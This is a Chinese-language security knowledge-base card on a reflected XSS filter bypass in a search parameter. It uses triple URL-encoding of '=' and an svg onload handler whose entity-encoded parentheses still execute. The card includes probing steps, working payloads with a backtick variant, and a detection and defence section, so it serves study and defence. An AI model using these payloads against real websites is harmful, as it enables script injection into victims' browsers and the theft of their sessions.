---
id: web-generic-xss-multilayer-urlencode-svg-onload-entity-paren-bypass
title: 反射型 XSS 黑名单绕过：三层 URL 编码绕过 onload= 过滤，svg onload 属性里实体化的括号仍被执行
type: scenario
domain: web
path: web/generic/xss
technique: xss-multilayer-urlencode-onload-entity-paren-bypass
tags:
- xss
- bypass
- url-encoding
- blacklist
- svg
- onload
- html-entity
- reflected-xss
- filter-bypass
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1368
  verified_at: '2026-12-18T16:51:17+08:00'
  notes: 已对照原文全文与 10 张 Burp 截图逐项核对：02/03 响应 value="233">[removed]；04 括号实体化为 alert&#40;233&#41;；05 响应 <img >；06 <svg/onload> 原样保留；07 输入 onload= 响应变 <svg >（/onload= 被删）；08 三层编码 %25%32%35%25%33%33%25%36%34 响应还原为 <svg/onload=>；09 响应 <svg/onload=alert&#40;233&#41;>；10 弹窗成功。已按截图修正草稿与卡片中 02/05/07/09 的响应转录及三层编码连解说明（%25%33%64→%3d→=，标准等价写法 %25253d）。PoC 未执行；原文无版本信息，未设 affected_versions。
url: /docs/web/generic/xss/web-generic-xss-multilayer-urlencode-svg-onload-entity-paren-bypass/
draft: false
kb_aliases:
- 三层 URL 编码 XSS 绕过
- onload= 过滤绕过
- svg onload 实体括号 XSS
- 括号实体化 XSS
- 多层 URL 编码绕过 XSS 过滤
- multilayer urlencode xss bypass
---

## 一句话结论

搜索参数 `key` 原样反射进 `<input ... value="...">` 属性，服务端黑名单会删除 `<script>`（大小写不敏感）、删掉 `<img` 的 `src`、把 `(` `)` 转成 HTML 实体 `&#40;` `&#41;` 并把 `/onload=` 置空；把 `=` 做三层 URL 编码（`%25%32%35%25%33%33%25%36%34`）即可让过滤时看不到 `=`、输出时还原，再用 `<svg/onload=...>` 触发事件，括号虽被实体化仍会被 HTML 解析器解码执行，得到反射型 XSS。

## 原理

- **反射点**：搜索表单提交到 `/index/search`，参数 `key` 原样出现在响应 `<input type="text" name="key" class="search_in" value="233">` 的 `value` 属性里。用 `233">` 可闭合属性值与 input 标签，在标签外插入自己的标签。
- **逐项探测到的过滤行为**（原文 Burp 截图）：
  - `key=233"><script>` → 响应 `value="233">[removed]"/>`：`<script>` 被删除；换 `<scriPt>` 仍被删，说明规则不区分大小写。
  - `key=233">alert(233)` → 响应 `alert&#40;233&#41;`：圆括号被 HTML 实体编码。
  - `key=233"><img src` → 响应 `<img >`：`src` 属性被过滤掉。
  - `key=233"><svg/onload`（不带 `=`）→ 响应保留 `<svg/onload`：svg 标签和 onload 事件名没被关键字拦截。
  - `key=233"><svg/onload=` → 响应变成 `<svg >`：`/onload=` 被整体替换为空。
- **三层 URL 编码绕 `=` 过滤**：对 `=` 做两层 URL 编码仍被过滤；做三层编码（原文写法 `%25%32%35%25%33%33%25%36%34`，按逐字符百分号编码连解三层为 `%25%33%64` → `%3d` → `=`；等价的标准写法为 `%25253d`）后通过。原因是过滤发生在 URL 解码之前/之间的某一层：此时参数里还没还原出 `=`，`/onload=` 匹配不到；到输出 HTML 时该串已解码回 `=`，响应里出现 `<svg/onload=alert&#40;233&#41;>`。原文只给出“三次编码可行”的观测，未公开服务端解码/过滤的先后顺序。
- **实体化的括号仍执行**：响应把括号写成 `&#40;` `&#41;`，但 HTML 解析器在把属性值交给事件处理器之前会先把字符引用解码成 `(` `)`，所以 onload 里实际执行 `alert(233)`（原文表述为“实体编码位于 <svg> 标签中可直接执行实体字符”）。
- **括号被编码时的替代写法**：不用圆括号，用 JS 标签模板语法 ``alert`233` `` 调用（反引号调用 == 函数调用）。
- **为什么成立**：黑名单按字面匹配，浏览器按 HTML/JS 语法解析；URL 解码层数差与属性值里的 HTML 实体解码都发生在过滤之后。

## 触发条件

- 参数（本例 `key`）反射进 HTML 属性值且引号未被转义（能用 `"` 闭合），响应为 text/html 且未做上下文实体编码。
- 服务端是黑名单式处理：删 `<script>`、删 `img` 的 `src`、括号实体化、`/onload=` 置空等，没有上下文编码或白名单。
- 输入经过的 URL 解码次数与过滤发生时机存在层级差（本例要对 `=` 做三次 URL 编码才绕过）。
- 反射型：需诱导受害者提交/访问该带 payload 的搜索请求。

## 利用步骤

1. 在搜索参数发现回显，确认可用 `233">` 闭合 `value` 属性。
2. 逐项探测过滤：`<script>`/`<scriPt>` 被删、`<img src` 的 src 被删、`()` → `&#40;&#41;`、`<svg/onload` 保留、`<svg/onload=` 被置空。
3. 对 `=` 做 URL 编码：一、两次仍被过滤，三次编码（原文写法 `%25%32%35%25%33%33%25%36%34`，等价标准写法 `%25253d`）通过。
4. 组合 payload：`233"><svg/onload%25%32%35%25%33%33%25%36%34alert(233)>`。
5. 响应中 `(` `)` 变为 `&#40;` `&#41;`，但仍在 SVG onload 属性里被解码执行 → 弹窗 POC 成功。

## PoC

```text
POST /index/search  (form name=search, method=post, accept-charset=utf-8)
key=233"><svg/onload%25%32%35%25%33%33%25%36%34alert(233)>

# %25%32%35%25%33%33%25%36%34 连解三层：%25%33%64 → %3d → =
# 响应（原文截图）：
<input type="text" name="key" class="search_in" value="233"><svg/onload=alert&#40;233&#41;>"/>
# 括号被实体化仍可执行；不用括号的等价写法（反引号调用）：
key=233"><svg/onload%25%32%35%25%33%33%25%36%34alert`233`>
```

## 变体与关联

- 变体：括号被过滤/实体化时用反引号标签模板 ``alert`233` `` 省掉圆括号，见 [[web-generic-xss-attribute-reflection-onauxclick-backtick-bypass]]、[[web-generic-xss-tagged-template-blacklist-bypass]]。
- 变体：`<svg/onload>` 可换其它未被黑名单收录的标签/事件（如 `img src` 未被删时用 `<img src=x onerror=...>`）。
- 关联：[[web-generic-xss-filter-bypass-encoding-obfuscation]] 与 [[web-generic-xss-encoding-bypass-entity-unicode-hex-octal-base64]]（编码/实体类绕过通法）、[[web-generic-xss-html-tag-filler-waf-regex-bypass]]（标签语法位置填充符）、[[web-generic-xss-double-html-entity-decode-before-filter-bypass]]（过滤前 HTML 解码的同类层级错位）。
- 边界：服务端对参数做上下文 HTML 编码（引号变 `&quot;`）、白名单或严格 `<` `>` 拦截时整条链失效；解码层数恰好足够时三层编码也会被过滤，层级需按目标实现实测。

## 检测与防御

- 检测：参数/访问日志里出现多层 URL 编码（`%25%32%35…`/`%2525`）、`<svg/onload`、`&#40;`/`&#41;` 等特征（解码后仍含事件属性）；对同一参数从 `<script>`→`<scriPt>`→编码变体的连续探测做 WAF 告警。
- 防御：输出到属性时做上下文 HTML 实体编码（包括引号 `"` `'`）；改用白名单（如搜索词只允许字母数字/汉字并可先解码归一化后再校验）；不要用黑名单 `str_replace` 删关键字；用 HTML 解析器规范化后再检测；加 CSP 禁止内联事件处理器。
